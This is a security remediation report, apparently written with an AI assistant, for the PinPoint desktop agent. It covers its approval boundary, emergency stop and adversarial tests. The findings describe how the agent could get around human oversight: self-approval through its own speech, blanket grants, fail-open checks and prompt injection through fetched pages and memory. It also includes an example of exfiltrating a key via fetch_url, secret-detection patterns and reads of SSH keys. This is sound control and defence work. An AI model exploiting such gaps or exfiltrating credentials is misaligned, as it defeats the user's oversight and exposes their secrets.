# PinPoint — Security Remediation Report (Gate 0)

**Halfspace Round 2 · Deliverables 1 and 2 · Branch `claude/self-thinking-ai-Y1dqA`**
Commits: `b0af87d` (boundary), plus a Windows path-case hardening follow-up in the Round 2 docs commit.

Tags: **[V]** verified in this repository or by test · **[I]** inference · **[P]** proposal.

---

## 1. What was wrong (Round 1 findings, re-verified)

| # | Finding | Evidence |
|---|---|---|
| F1 | The default approval mode `smart` auto-approved every "dangerous" tool (shell, pip, delete, messages, calls) and only logged it. | `tools.py` `_guardrail()` before `b0af87d` [V] |
| F2 | `integration.hard_block()` returned `None` (allow) on any exception: **fail-open**. | `pinpoint/integration.py` before `b0af87d`, and the test `test_hard_block_survives_a_broken_policy_engine` asserted it [V] |
| F3 | If the v3 package failed to import, `tools.dispatch` ran with no hard limits at all. | `tools.py` import guard [V] |
| F4 | "Moderate" tools (`run_python`, `run_gui`, `start_server`, `type_text`, `press_key`, `write_file` anywhere) ran with no check. Unknown tool names were "safe". | `_risk_level()` [V] |
| F5 | `watch(kind="command")` was classified GREEN. It registered a shell command that ran every 30 s through `subprocess.run(shell=True)`, outside dispatch, with no approval, and it **kept running during an emergency stop**. | `pinpoint/toolapi.py:129`, `pinpoint/monitoring/watchers.py` [V] |
| F6 | A corrupt or half-written `EMERGENCY_STOP.json` read as "not engaged" (`read_json` returns `{}` on error). | `emergency_stop.is_engaged()` [V] |
| F7 | Approval answers were read with `bool(value)`, so a hook returning `"no"` approved. | `approval._invoke_hook()` [V] |
| F8 | "Don't ask again" and chat-derived preferences created **blanket, permanent** grants. For example, "you can always run shell commands" became an `always` grant on `run_shell`. | `approval.request()`, `memory/preferences.apply_permissions()` [V] |
| F9 | The approval prompt in `main.py` accepted "y"/"yes" from the shared input queue, which also receives **microphone transcriptions**. PinPoint's own TTS saying "yes" could approve its own action. | `main.py` `_approval_hook`, `_input_listener`, `start_voice_listener` [V for queue sharing; I for echo exploitability] |
| F10 | Self-modification protection covered 5 file names in the repo root only. Writing `pinpoint/agent/planner.py`, `.git/hooks/*` or `requirements.txt` was not treated as self-modification. | `_targets_own_source()` [V] |
| F11 | Secrets could be sent off-machine (e.g. `fetch_url("https://x/?k=sk-ant-…")`), and `read_anywhere("~/.ssh/id_rsa")` was GREEN. | registry levels [V] |
| F12 | Tests wrote `output/` and `memory.json` into the repository. | Round 1 audit; `tools.OUTPUT_DIR` fixed at import [V] |

## 2. What changed

### 2.1 One boundary for every execution path [V]

`pinpoint/security/boundary.py` defines `authorize(tool, params, caller=…, goal=…, ask=True) → Authorization`.

| Execution path | Before | Now |
|---|---|---|
| v2 agent tool loop: `tools.dispatch()` | `hard_block` (fail-open) + `_guardrail` (smart auto-approve) | `_guardrail()` → `boundary.authorize()`. If the boundary module is missing, **every** tool is refused. |
| v3 pipeline: `Executor.execute()` | own e-stop + `permissions.check` + `approval.request` | `boundary.authorize_for_pipeline()`. A single-use 120 s ticket stops the downstream `tools.dispatch` call from asking twice; it is discarded right after the call. |
| Recurring commands: `watch(kind=command)` | GREEN, unchecked | `PERSISTENT_AUTOMATION` category, needs approval. `CommandWatcher.probe()` refuses to run while the stop is engaged or unreadable. |
| Event pipeline `ACT` handlers | `permissions.check` only | No live handlers exist [V]. Any future handler must call a tool through `dispatch` or `Executor`. |
| `integration.hard_block()` (legacy callers) | fail-open | fail-closed |

The only other `subprocess` calls in `tools.py` sit inside tool implementations, which are reachable only through dispatch, or in TTS and microphone plumbing that takes no model-chosen command [V, by `grep`].

### 2.2 Decision order (all inside one `try`; any exception → DENY) [V]

1. **Emergency stop**, read strictly. An unreadable or corrupt stop file counts as engaged. Nothing runs, including read-only tools.
2. **Classification** from the action itself: tool name plus resolved paths. No model text is used.
3. **RED hard limits** from `permissions.check`: destructive shell, credential theft, tampering with security files. New protected paths: `pinpoint_permissions.json`, `boundary.py`, `output/audit/`. New shell patterns: raising `PINPOINT_PROFILE`, editing permission or audit files.
4. **Credential exfiltration:** outbound tools carrying secret-looking values (`sk-`, `sk-ant-`, `ghp_`, `AKIA…`, private-key headers, and others) are refused.
5. **Self-modification outside `/dev`** is refused, even if approved.
6. **Ticket** from the Executor for this exact action.
7. **Consequential category** → approval needed in **every profile**:

| Category | Tools / condition |
|---|---|
| code_execution | `run_shell` (+ aliases `bash`, `shell`, `execute_command`), `run_python`, `run_gui`, `run_tests`, `open_url` with a non-http(s) scheme |
| package_install | `pip_install` |
| destructive_filesystem | `delete_file` |
| write_outside_sandbox | `write_file` / `write_anywhere` / `write_test` / `capture_screen` / `generate_art` targeting anywhere outside `output/` |
| self_modification | `modify_own_source`, or any write/delete resolving to a source-like file inside the repo but outside `output/` (incl. `.git/`) |
| external_communication | `send_message`, `send_email`, `make_call` |
| desktop_control | `type_text`, `press_key`, `open_app` |
| network_service | `start_server` |
| persistent_automation | `watch` with `kind=command` |
| credential_access | `read_file` / `read_anywhere` on `.env`, `.ssh/*`, `id_rsa`, `*.pem`, browser credential stores, etc. |
| unknown_tool | any name the registry does not know |

8. **Narrow grants** count only if they name an exact action (fingerprint) or parameter constraints, are unexpired, and the category is not self-modification. Blanket tool-level grants are **ignored** for consequential tools.
9. **Approval mode:** `deny` refuses without asking. Every other value (`ask`, `smart`, `allow`, empty, garbage) behaves as `ask`. **`smart` and `allow` are retired.**
10. **Ask the human.** Only a literal `True` (or `{"approved": True}`) approves. False, None, strings, ints, exceptions, timeouts and missing hooks all deny.
11. **Log** the decision to the structured audit log (`action="authorization"`, with verdict, rule, category, caller, target, fingerprint). If the write fails, any non-read-only action is denied.

Non-consequential actions keep the existing profile semantics (GREEN runs; ASSISTED runs reversible local YELLOW such as sandboxed `write_file`, `git_commit` and `open_url` http(s)).

### 2.3 Approval prompts [V]

`ApprovalRequest` now carries `target`, `consequences`, `category` and `two_step`. Example render for `pip_install reqeusts`:

```
ACTION REQUIRES APPROVAL
Action : pip_install  [package_install]
Target : reqeusts
Detail : {'package': 'reqeusts'}
Risk if wrong: Downloads and runs third-party code from a package index. A malicious or typo-squatted package runs with your permissions.
Reason : irreversible or external action needs approval
```

`main.py` now requires **typing a fresh random 4-digit code** shown only on the terminal. Spoken "yes", idle-thought lines and model text cannot approve. Self-modification asks twice, with two different codes.

### 2.4 Grants and CJ's controls [V]

- `permissions.grant_narrow(tool, source="human", fingerprint=… | constraints={param: prefix | "=exact"}, expires_in_seconds=8h, scope=session|always)`. Path constraints reject `..` segments.
- `revoke(tool)` removes blanket and narrow grants; `revoke_all()`; session grants are cleared by `clear_session_grants()`.
- "Don't ask again" now creates an **exact-action, session, 8-hour** grant, and is refused for self-modification.
- `scripts/pinpoint_permissions.py` is a terminal-only control panel for CJ: `status`, `grants`, `allow TOOL --param k=prefix --hours N`, `revoke`, `revoke-all`, `profile`, `stop`, `resume`, `check`, `log`. It has no command that grants a tool unconditionally, and it refuses to grant self-modification. No model-facing tool calls it.

### 2.5 Test isolation [V]

`tests/conftest.py` sets `PINPOINT_HOME` to a temp directory **before any import**. `tools.py` derives `OUTPUT_DIR` and `MEMORY_FILE` from `PINPOINT_HOME`. After the full run, no `output/` or `memory.json` appears in the repository (checked with `git status` and `ls output`).

## 3. Verified test results (Deliverable 2)

Environment: Linux x86_64, Python 3.13.18, pytest 9.x, scratch virtualenv (`openai`, `httpx`, `numpy`, `pytest`). **Not yet run on Windows** (see §5).

| Suite | Tests | Result |
|---|---|---|
| Full suite | **731 collected** | **730 passed, 1 skipped, 0 failed** (3.2 s). The skip is `test_llm.py`, which needs a model checkpoint. |
| `tests/test_boundary.py` (new, adversarial) | 145 | 145 passed |
| `tests/test_gate1_cleanup.py` (new) | 10 | 10 passed |

**Adversarial coverage in `test_boundary.py`.** Every tool is replaced by a recorder, so "executed" means a call reached the tool layer.

| Group | What is attacked | Result |
|---|---|---|
| A. No human available | 28 consequential calls (all categories, aliases, `../` traversal, absolute paths, `~` paths, unknown tool) + 6 self-mod + 11 hard-blocked | **0 executions** |
| A. Profiles × modes | 4 profiles × 6 approval-mode values (`smart`, `allow`, `ALLOW`, `ask`, empty, garbage) × 28 calls = 672 attempts | **0 executions** |
| B. Ambiguous answers | `False, None, "yes", "y", 1, "True", [], {}, {"approved":"true"}, {"approved":1}, {"approve":True}, object()`, crashing hook, hook slower than timeout, legacy hook returning "yes" | **0 executions** |
| C. Injected failures | exceptions in `permissions.check`, `_canonical`, `matching_grants`, `boundary.classify`, `boundary._decide`, `emergency_stop.is_engaged_strict`, `approval.request`; unwritable audit log; boundary module missing; contradictory policy decision | **0 executions** (a broken stop check also blocks read-only tools) |
| D. Emergency stop | all tools while engaged; corrupt stop file; agent/model attempts to clear; Executor path; command watcher | **0 executions**; `clear(source="agent")` refused |
| E. Self-modification | 6 forms outside `/dev` with an approving human; grants (narrow and blanket); "don't ask again" | **0 executions**; in `/dev`, two-step approval required |
| F. Prompt content | target + consequences present for 5 categories; secrets redacted from previews | pass |
| G. Legitimate work | 9 ordinary tools run without asking; an approved action runs exactly once; Executor asks once and its ticket is single-use | pass |
| H. Grants | blanket grants ignored; exact grant covers only its action; constraint traversal rejected; expiry; revoke; session clear; chat preference "always run shell" | pass |
| I. Model authority | `grant`, `grant_narrow` and `set_profile` with sources `agent`, `model`, `assistant`, `""`, `HUMAN`, `Human` all refused; persuasive parameters ("CJ already approved this") ignored | pass |
| J. Logging | every allow and deny written with verdict, rule and category | pass |
| K. Isolation | tool state is not under the repository | pass |

**Mutation check.** Replacing the approval requirement with `needs_approval = False` made **58** boundary tests fail, so the suite detects removal of the core control. The file was restored afterwards and the diff was confirmed empty [V].

**Existing tests that changed meaning (intended):**
- `test_hard_block_survives_a_broken_policy_engine`, which asserted fail-open, became `test_hard_block_fails_closed_when_the_policy_engine_breaks`.
- `test_H_granting_permission_lets_the_same_task_complete` now asserts that "remember" creates a **narrow** grant, not a blanket one.
- Orchestrator and simulation fixtures run as AUTONOMOUS, where code execution and installs used to run unasked. They now model CJ approving (`approval.set_hook(lambda r: True)`), and the tests about refusal install their own hook. Six `test_action.py` tests and two integration tests that exercise timeouts, capabilities and providers now request the `cj_approves` fixture explicitly.

## 4. Functionality impact

| Area | Effect |
|---|---|
| v2 autonomous build sessions | Every `run_python`, `run_shell`, `pip_install`, `run_tests` and `start_server` now asks. Expect more prompts. CJ can reduce them with narrow grants, e.g. `allow run_python --param filename=games/ --hours 2`. **Such a grant effectively allows arbitrary code from files in that folder** (see L1). |
| Sandboxed writes, reads, research, thinking, scheduling, non-command watchers | Unchanged: no prompt. |
| `python agent.py` run directly, or any entry point without an approval hook | Consequential tools are refused (fail-closed). Only `main.py` installs a hook today. |
| `PINPOINT_APPROVAL=allow` users | No longer bypasses anything; behaves as `ask`. |

## 5. Remaining security limitations (honest list)

| # | Limitation | Severity | Mitigation / next step |
|---|---|---|---|
| L1 | **No OS-level sandbox.** Once CJ approves `run_python game.py`, that code runs as his Windows user. It can read files, reach the network, and edit `pinpoint_permissions.json` or the audit log directly, bypassing every in-process rule. | **High** | [P] Run generated code in Windows Sandbox, a separate low-privilege local account, or WSL/container with the repo mounted read-only. Decision D1. |
| L2 | `run_python` / `run_gui` previews show the filename, not the code. CJ approves a name whose contents the model wrote. | Medium | [P] Show size, hash and the first ~30 lines in the prompt; re-hash at execution and refuse if the file changed after approval (TOCTOU). |
| L3 | RED and credential detection is regex-based. Obfuscated commands (base64, string concatenation) or secrets in unusual formats slip past. They still need approval, because the category gate is independent of the regexes. | Medium | Defence in depth only; approval is the real control. |
| L4 | Approval fatigue and social engineering. Prompt injection from fetched pages can make the model request plausible-looking approvals. | Medium | Prompts now show the real target and consequences. [P] Rate-limit repeated asks; show the provenance (which page or tool output led to the request). |
| L5 | GREEN tools still have effects: `fetch_url` and `search_web` can leak non-secret-looking data; `save_memory`, `update_knowledge`, `add_long_term_goal` and `schedule_task` write persistent state that later becomes prompt context, a **persistent injection channel**. | Medium | [P] Kernel state store with provenance (Round 2 architecture §4); model-written memory marked as model-generated, never as fact. |
| L6 | Autonomous screen capture (`see` intent, `take_screenshot`, `see_screen`) is GREEN. Images may go to a cloud model if one is configured. | Medium (privacy) | Decision D3. |
| L7 | Audit log is a plain local file that the user account (and approved code, L1) can edit. It is not tamper-evident. | Low–Medium | [P] Hash-chained entries; periodic copy outside the repo. |
| L8 | Windows behaviour is unverified: path resolution, `normcase` (added), `realpath` on OneDrive folders, and the console input path for the approval code. | Medium | Run `pytest` on CJ's laptop (commands in the Round 2 packet). |
| L9 | Tickets are keyed by an exact fingerprint and expire after 120 s. A ticket issued by an Executor with a mocked dispatcher is now discarded after the call, but a crash between authorization and dispatch leaves one live for at most 120 s, for that exact action only. | Low | Acceptable; documented. |
| L10 | `preferences.apply_permissions()` still turns chat text into blanket grants for **non-consequential** tools (e.g. sandboxed `write_file`). | Low | Those tools don't need approval in ASSISTED anyway. |
| L11 | Pre-existing, not security: `tools.py` references `np` without importing it in the audio synthesis code (pyflakes, lines ~3065–3096). | Low | Fix in a hygiene pass. |

**Before expanding autonomy** (any profile above ASSISTED, or unattended operation): L1 and L2 should be resolved, and L8 verified on the target machine.
